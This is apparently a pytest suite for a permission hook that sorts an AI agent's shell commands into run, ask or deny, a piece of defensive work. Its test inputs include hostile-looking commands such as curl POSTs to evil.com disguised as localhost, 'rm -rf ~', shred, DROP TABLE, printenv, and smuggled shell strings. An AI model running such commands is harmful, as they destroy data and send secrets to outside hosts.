"""The hook asks only for what matters (ADR-0090): the scenarios of the change's delta."""

import shutil

import pytest

from aifw.common import read_yaml, write_yaml
from test_hooks import decision
from test_workflows import init


def configure(root, **values):
    file = root / ".aifw/permissions.yaml"
    write_yaml(file, dict(read_yaml(file), remoteMutation="branches", commits="allow") | values)


def classify_data(root, value):
    manifest = read_yaml(root / "aifw.yaml")
    manifest["spec"]["dataClassification"] = value
    write_yaml(root / "aifw.yaml", manifest)


@pytest.fixture
def repo(tmp_path, repo_template):
    shutil.copytree(repo_template, tmp_path, dirs_exist_ok=True)
    configure(tmp_path)
    return tmp_path


def ask(root, command):
    return decision(root, "Bash", command=command)


CODE = "python - <<'EOF'\nimport requests\nEOF"
LOCAL = "curl -X POST http://localhost:3000/a"


@pytest.mark.parametrize(
    "command",
    [
        CODE,
        "node -e \"fetch('https://example.com')\"",
        'python -c "import socket; print(1)"',
        # writes to localhost run
        LOCAL,
        "curl -X POST http://127.0.0.1:8080",
        "curl -sS -XPOST -H 'Content-Type: application/json' -d '{}' http://localhost/a",
        "curl --request PUT --data @body.json -o /dev/null http://localhost:3000/a?x=1",
        "Invoke-RestMethod -Method Post -Uri http://localhost:3000/a -Body x",
        # a lease push to a work branch runs
        "git push --force-with-lease origin feat/x",
        "git push --force-with-lease=feat/x:abc123 origin feat/x",
        "git push --force-with-lease --force-if-includes -u origin feat/x",
        # deleting files runs
        "Remove-Item -Recurse .aifw/changes",
        'rm -rf "$DIR"',
        "find . -name aifw.yaml -delete",
        "python -c \"import shutil; shutil.rmtree('.aifw')\"",
        # a package runner of an ordinary command runs
        "npx ctx7@latest library react",
        "npx create-next-app x",
        "uvx ruff check .",
        "npx playwright test",
        "npx -y @scope/tool@2",
        "npx --version",
        # deleting inside those folders runs
        "rm -rf .aifw/changes/active",
        "rm .aifw/routing.yaml",
        "rm -rf .claude/skills",
        "rm -rf docs/.aifw",
        # other globs run
        "rm -rf src/*",
        "rm -rf *",
        "rm -rf .aifw*",
        "rm -rf .aifw/changes/*",
        "rm -rf ./*.log",
        # What a runner runs is judged whatever options come before it: runner options add no question to an ordinary command
        "npx -y vercel env pull",
        "npx --location project cowsay hi",
        "uvx --color never ruff check .",
        "pnpm -C . dlx cowsay hi",
        "dart pub get",
        "dart pub add publish_tools",
        # localhost without a scheme or with redirects runs
        "curl -X POST localhost:3000/a",
        "curl -d x 127.0.0.1:8000",
        "curl -X POST http://localhost/a > resp.json",
        "curl -X POST http://localhost/a >> resp.json 2>&1",
        "curl -X POST http://localhost/a 2> err.txt",
        # Option values, redirects and glued PowerShell values: no question
        "uvx --refresh ruff format .",
        "uvx --no-progress --reinstall -U ruff format .",
        "npx --ignore-existing biome format .",
        "uvx --refresh poetry export",
        "pnpm dlx -C packages/format prettier --check .",
        "uvx --some-new-flag ruff format .",
        "dart pub add publish",
        "Invoke-RestMethod -Method:Post -Uri http://localhost:3000/a",
        "Invoke-RestMethod -Method Post -Uri:http://localhost:3000/a",
        "curl -X POST http://localhost/a > resp.json 2>&1",
        "curl -X POST http://localhost/a >> /dev/null",
        "curl -X POST http://localhost/a &>/dev/null",
        # a readable lease or a plain push of a variable runs
        "git push --force-with-lease origin HEAD",
        "git push --force-with-lease",
        "git push origin $B",
    ],
)
def test_these_run_without_asking(repo, command):
    assert ask(repo, command) is None


def test_network_names_in_a_script_file_run(repo):
    (repo / "send.py").write_text("import requests\n", encoding="utf-8")
    assert ask(repo, "python send.py") is None


@pytest.mark.parametrize(
    ("policy", "data", "expected"),
    [
        (dict(externalServices=dict(writes="denied")), "internal", "deny"),
        (dict(), "confidential", "deny"),
        (dict(), "restricted", "deny"),
    ],
)
def test_network_in_code_and_localhost_keep_their_limits(repo, policy, data, expected):
    configure(repo, **policy)
    classify_data(repo, data)
    assert ask(repo, CODE) == expected
    assert ask(repo, "curl -X POST https://example.com") == expected
    assert ask(repo, LOCAL) == expected


def test_other_actions_in_the_same_code_keep_their_rule(repo):
    configure(repo, externalServices=dict(writes="human-approval"))
    assert ask(repo, f"{CODE}\ncurl -X POST https://example.com") == "ask"


@pytest.mark.parametrize(
    "command",
    [
        # other forced pushes ask
        "git push --force-with-lease --force origin feat/x",
        "git push --force-with-lease -f origin feat/x",
        "git push --force-with-lease origin +feat/x",
        "git push --force-with-lease origin :feat/x",
        "git push origin --delete feat/x",
        "git push --force-with-lease -d origin feat/x",
        "git push --force-with-lease --mirror origin",
        "git push --force-with-lease --prune origin feat/x",
        "git push --force-with-lease origin main",
        "git push --force-with-lease --tags origin",
        "git -c remote.origin.push=HEAD:main push --force-with-lease",
        # deleting the project or a parent asks
        "rm -rf .",
        "rm -rf ./",
        "rm -rf ..",
        "cd .. && rm -rf .",
        "Remove-Item -Recurse -Force .",
        "git rm -r .",
        "find . -delete",
        "shred x",
        "psql -c 'DROP TABLE t'",
        # a package runner does not hide what it runs
        "npx vercel --prod",
        "npx -y vercel@latest --prod",
        "pnpm dlx vercel --prod",
        "yarn dlx vercel --prod",
        "bun x vercel --prod",
        "bunx vercel --prod",
        "npx --package vercel vercel --prod",
        "npx -p vercel@1 vercel --prod",
        "npx gh pr merge 1",
        "npx --call='vercel --prod'",
        # emptying the project or those folders asks
        "rm -rf .aifw/*",
        "rm -rf .claude/*",
        "rm -rf ./*",
        "rm -rf '.aifw'/*",
        # What a runner runs is judged whatever options come before it: publish or deploy
        "npx --location project vercel --prod",
        "pnpm dlx -C apps/web vercel --prod",
        "pnpm -C . dlx vercel --prod",
        "npx --yes -- vercel@latest --prod",
        "npm exec -- vercel@latest --prod",
        "npm exec --package=x -- vercel@latest --prod",
        "npm exec -- firebase-tools deploy",
        "npx firebase-tools deploy",
        "npx netlify-cli deploy --prod",
        # deleting the home folders asks
        "rm -rf ~/.claude",
        "rm -rf ~/.aifw",
        "rm -rf ~/.claude/*",
        "Remove-Item -Recurse ~/.claude",
        # a look alike of localhost still asks
        # Option values, redirects and glued PowerShell values: publishing or leaving the machine still asks
        # Shell strings handed to a runner.
        'npx -p typescript -c "rm -rf ."',
        'npm exec -p x -c "git push --force origin feat/x"',
        'pnpm dlx --shell-mode "vercel --prod"',
        'pnpm dlx -s "firebase deploy"',
        'pnpm -c dlx "vercel --prod"',
        # a lease push to a ref the hook cannot read asks
        "git push --force-with-lease origin $B",
        "git push --force-with-lease origin ${B}",
        "git push --force-with-lease origin HEAD:$B",
        'git push --force-with-lease origin "$(git rev-parse --abbrev-ref HEAD)"',
        "git push --force-with-lease origin $(cat branch)",
        "git push --force-with-lease origin `cat branch`",
        "git push --force-with-lease origin %B%",
        "git push --force-with-lease=feat/x origin $B",
        "git push --force-with-lease $ARGS",
        "git push $ARGS --force-with-lease",
        "git push --force-with-lease origin @{u}",
    ],
)
def test_these_ask(repo, command):
    assert ask(repo, command) == "deny"


@pytest.mark.parametrize(
    "command",
    [
        # external writes and publication (PRAC-81)
        "curl -X POST https://example.com",
        "curl -X POST http://localhost.evil.com/a",
        "curl -X POST http://localhost@evil.com/a",
        "curl -X POST http://localhost:80@evil.com/a",
        "curl -X POST http://evil.com/?u=http://localhost",
        "curl -X POST http://localhost/a https://evil.com",
        "curl -X POST http://localhost/a evil.com",
        "curl -d x https://evil.com -H 'Referer: http://localhost'",
        "curl -X POST --proxy http://evil.com:1 http://localhost/a",
        "curl -X POST -x evil.com:1 http://localhost/a",
        "curl -sx evil.com:1 -d x http://localhost/a",
        "curl -X POST --connect-to localhost:80:evil.com:80 http://localhost/a",
        "curl -X POST --resolve localhost:80:1.2.3.4 http://localhost/a",
        "curl -X POST -L http://localhost/a",
        "curl -X POST -K cfg http://localhost/a",
        "http_proxy=http://evil.com:1 curl -X POST http://localhost/a",
        'curl -X POST "$URL"',
        "curl -X POST http://localhost/a $MORE",
        "Invoke-RestMethod -Method Post -Uri http://localhost/a -Proxy http://evil.com",
        "uvx twine upload dist/*",
        "uvx --from twine twine upload x",
        "uv tool run twine upload x",
        "pipx run --spec twine twine upload x",
        "npm exec -- npm publish",
        "npm x -- npm publish",
        "npx -c 'npm publish'",
        "uvx --color never twine upload dist/*",
        "pipx run --backend uv twine upload dist/*",
        "uvx -w keyring twine upload dist/*",
        "uvx 'twine>=5' upload dist/*",
        "uvx twine[keyring] upload dist/*",
        "uvx twine~=5.0 upload dist/*",
        "npx -yp cowsay npm publish",
        "uv tool -q run twine upload dist/*",
        "uv -q tool run twine upload dist/*",
        "npm -y exec -- npm publish",
        "uvx -- twine==5 upload x",
        "dart pub -C packages/app publish --force",
        "flutter pub -v publish",
        "curl -X POST localhost.evil.com",
        "curl -X POST localhost@evil.com",
        "curl -X POST localhost:80@evil.com",
        "curl -X POST localhost/a > resp.json https://evil.com",
        "uvx --color never twine upload x",
        "dart pub lish",
        "dart pub -C app lish",
        "curl -X POST http://localhost/a >> /dev/null https://evil.com",
        "curl -X POST http://localhost/a >> /dev/null -L",
        "curl -X POST http://localhost/a &>/dev/null https://evil.com",
        'curl -X POST http://localhost/a ">" https://evil.com',
        "curl -X POST http://localhost/a > out.txt -L",
        "Invoke-RestMethod -Method:Post -Uri:http://evil.com",
        "uvx 'twine >= 5' upload x",
    ],
)
def test_these_run_unless_external_writes_ask(repo, command):
    assert ask(repo, command) is None
    configure(repo, externalServices=dict(writes="human-approval"))
    assert ask(repo, command) == "ask"


@pytest.mark.parametrize(
    "command",
    [
        "npm install left-pad",
        "npx create-next-app demo",
        "uv tool install --force .",
        "uvx ruff check",
        "pip install x",
        "git clone https://github.com/o/r",
        "gh repo clone o/r",
    ],
)
def test_installs_run_unless_the_policy_asks(repo, command):
    assert ask(repo, command) is None
    configure(repo, installs="ask")
    assert ask(repo, command) == "ask"


def test_an_install_does_not_hide_the_rest_of_the_line(repo):
    configure(repo, externalServices=dict(writes="human-approval"))
    assert ask(repo, "npm install && npm publish") == "ask"


@pytest.mark.parametrize(
    "command",
    [
        "git add -A && git commit -m x && git push -u origin feat/x && gh pr create --title t --body b",
        "echo x > f && git commit -m x",
        "curl -s https://example.com && git commit -m x",
        "python gen.py && git commit -am x",
    ],
)
def test_a_commit_beside_other_commands(repo, command):
    assert ask(repo, command) is None
    configure(repo, commits="ask")
    assert ask(repo, command) == "ask"


def test_a_commit_beside_a_default_branch_push_asks_for_the_push(repo):
    assert ask(repo, "git commit -m x && git push origin main") == "deny"


def test_a_lease_push_still_asks_where_no_branch_rule_places_it(repo):
    configure(repo, remoteMutation="autonomous")
    assert ask(repo, "git push --force-with-lease origin main") == "ask"


@pytest.mark.parametrize("command", ["rm -rf .git", "rm .claude/settings.json", "rm -rf .aifw/runs"])
def test_the_fixed_core_is_still_denied(tmp_path, command):
    init(tmp_path)
    assert ask(tmp_path, command) == "deny"


def test_the_runner_adds_no_question_for_a_trusted_package(repo):
    configure(repo, installs="ask", trustedPackages=["ctx7"])
    assert ask(repo, "npx ctx7@latest library react") is None


@pytest.mark.parametrize(
    "command",
    [
        "rm -rf .aifw",
        "rm -rf .claude/",
        "Remove-Item -Recurse -Force .aifw",
        "cd docs && rm -rf ../.claude",
        "find .aifw -delete",
    ],
)
def test_deleting_the_folders_that_hold_the_fixed_core_asks(repo, command):
    (repo / "docs").mkdir(exist_ok=True)
    assert ask(repo, command) == "deny"


def test_runner_options_do_not_hide_a_secret_read(repo):
    assert ask(repo, "uvx -w requests printenv") == "deny"


@pytest.mark.parametrize("command", ["npm x cowsay", "npm -y exec -- cowsay", "uv -q tool run cowsay"])
def test_every_runner_form_counts_as_an_install(repo, command):
    configure(repo, installs="ask")
    assert ask(repo, command) == "ask"


@pytest.mark.parametrize("branch", ["feat/x", "main"])
def test_a_lease_push_stays_denied_where_destructive_changes_are(repo, branch):
    configure(repo, destructiveChanges="denied")
    assert ask(repo, f"git push --force-with-lease origin {branch}") == "deny"


def test_deleting_inside_the_home_folders_runs(repo):
    assert ask(repo, "rm ~/.claude/plans/x.md") is None


def test_human_approval_for_external_writes_does_not_hold_local_or_code(repo):
    configure(repo, externalServices=dict(writes="human-approval"))
    assert ask(repo, CODE) is None
    assert ask(repo, LOCAL) is None
    assert ask(repo, "curl -X POST https://example.com") == "ask"


def test_a_localhost_redirect_keeps_its_own_rule(repo):
    assert ask(repo, "curl -X POST localhost:3000/a > .aifw/runs/x") == "deny"


@pytest.mark.parametrize("command", ["rm -rf ~", "rm -rf ~/*"])
def test_deleting_a_home_outside_the_project_asks(repo, tmp_path_factory, monkeypatch, command):
    home = tmp_path_factory.mktemp("home")
    monkeypatch.setenv("HOME", str(home))
    monkeypatch.setenv("USERPROFILE", str(home))
    assert ask(repo, command) == "deny"


def test_a_spaced_requirement_is_not_a_shell_string(repo):
    assert ask(repo, 'uvx "ruff >= 0.5" check .') is None
